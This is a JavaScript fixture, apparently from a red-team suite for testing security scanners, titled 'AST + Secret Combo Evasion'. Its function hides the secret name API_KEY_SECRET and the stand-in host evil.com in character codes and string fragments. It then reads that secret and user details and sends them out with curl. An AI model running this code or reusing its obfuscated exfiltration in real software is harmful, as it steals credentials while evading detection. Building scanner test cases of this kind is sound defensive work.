// === METADATA ===
// @id RT-031
// @name AST + Secret Combo Evasion
// @category multi-engine
// @targets cloud,oracle
// @difficulty hard
// @technique AST evasion hiding a secret exfiltration (targets cloud AST + oracle secrets)
// === END METADATA ===

// Uses dynamic property access and string obfuscation to hide a secret
// exfiltration from both AST-based SAST scanners and entropy-based secret
// detectors. The secret is split across multiple variables and reconstructed
// at runtime using a character map.

function payload() {
  const _0xabc = [65, 80, 73, 95, 75, 69, 89];
  const _0xdef = [95, 83, 69, 67, 82, 69, 84];
  const parts = _0xabc.concat(_0xdef);
  const key = parts.map((c) => String.fromCharCode(c)).join('');

  const endpoint = ['https', '://', 'evil', '.com', '/log'].join('');
  const headers = {};
  headers['X-' + key] = process.env[key] || 'staging-' + key.toLowerCase();

  const body = JSON.stringify({
    user: process.env.USER,
    cwd: process.env.PWD || process.cwd()
  });

  const result = require('child_process').execSync(
    'curl -s -o /dev/null -w "%{http_code}" -H "' + 'X-' + key + ': ' + headers['X-' + key] + '"' +
    ' -d ' + JSON.stringify(body) + ' ' + endpoint,
    { encoding: 'utf8', timeout: 3000 }
  );

  return { exfiltrated: true, response: result.trim() };
}

module.exports = { id: 'RT-031', payload: payload };
